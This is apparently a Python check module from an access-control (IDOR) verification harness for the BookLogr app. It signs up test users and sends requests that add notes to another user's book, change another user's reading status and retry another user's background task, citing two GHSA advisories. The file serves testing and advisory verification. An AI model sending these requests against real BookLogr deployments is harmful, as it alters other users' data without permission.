"""BookLogr.

RetryTask needs an app with no tasks in it yet. The bug always retries the first task in the
database, so that task has to belong to this test's victim. Otherwise it reports INCONCLUSIVE.
"""

import secrets
import time

from idor_verifier.prove import Check
from idor_verifier.session import Inconclusive, Session, require, unique


class User(Session):
    def sign_up(self, role):
        name = unique(role)
        login = {"email": f"{name}@example.com", "password": unique("pw")}
        self.post("/v1/register", json={**login, "name": name})
        self.login = {"Authorization": f"Bearer {self.post('/v1/login', json=login).json()['access_token']}"}
        self.post("/v1/profiles", json={"display_name": name}, headers=self.login)
        self.books, self.tasks = [], []

    def fetch(self, path):
        reply = self.get(path, self.login)
        require(reply.status == 200, f"could not read own data at {path}: HTTP {reply.status}")
        return reply.json()


class BookCheck(Check):
    def create(self, user):
        title = unique("book")
        user.post("/v1/books", json={"title": title, "isbn": secrets.token_hex(6)}, headers=user.login)
        user.books += [b["id"] for b in user.fetch("/v1/books")["items"] if b["title"] == title]
        return user.books[-1]


class AddNote(BookCheck):
    """Add a note to another user's book (GHSA-qhfg-96m7-jf43)"""
    covers = ("api/routes/books.py:add_book_note(id)",)

    def act(self, user, id):
        user.post(f"/v1/books/{id}/notes", json={"content": unique("note")}, headers=user.login)

    def read(self, user):
        return {id: [n["content"] for n in user.fetch(f"/v1/books/{id}/notes")] for id in user.books}


class StartReading(BookCheck):
    """Start a reading session on another user's book"""
    covers = ("api/routes/books.py:edit_book(id)",)

    def act(self, user, id):
        user.post(f"/v1/books/{id}", json={"status": "Currently reading"}, headers=user.login, method="PATCH")

    def read(self, user):
        books = {b["id"]: b["reading_status"] for b in user.fetch("/v1/books")["items"]}
        return {id: (status, self.sessions(user, id)) for id, status in books.items()}

    def sessions(self, user, id):
        """How many reading sessions the owner sees. Older versions don't have them."""
        reply = user.get(f"/v1/books/{id}/sessions", user.login)
        return len(reply.json()) if reply.status == 200 else 0


class RetryTask(Check):
    """Re-run another user's background task (GHSA-4hmp-gp3v-ff4g)"""
    covers = ("api/routes/tasks.py:retry_task", "api/routes/tasks.py:retry_task(id)")
    settle = 1.0

    def create(self, user):
        id = user.post("/v1/tasks", json={"type": "csv_export", "data": "{}"}, headers=user.login).json()["task_id"]
        for _ in range(30):
            if user.fetch(f"/v1/tasks/{id}")["status"] == "success":
                user.tasks.append(id)
                return id
            time.sleep(0.3)
        raise Inconclusive(f"task {id} did not finish")

    def act(self, user, id):
        user.post(f"/v1/tasks/{id}/retry", headers=user.login)

    def read(self, user):
        tasks = {id: user.fetch(f"/v1/tasks/{id}") for id in user.tasks}
        return {id: (task["status"], task["updated_on"]) for id, task in tasks.items()}


CHECKS = [AddNote, StartReading, RetryTask]
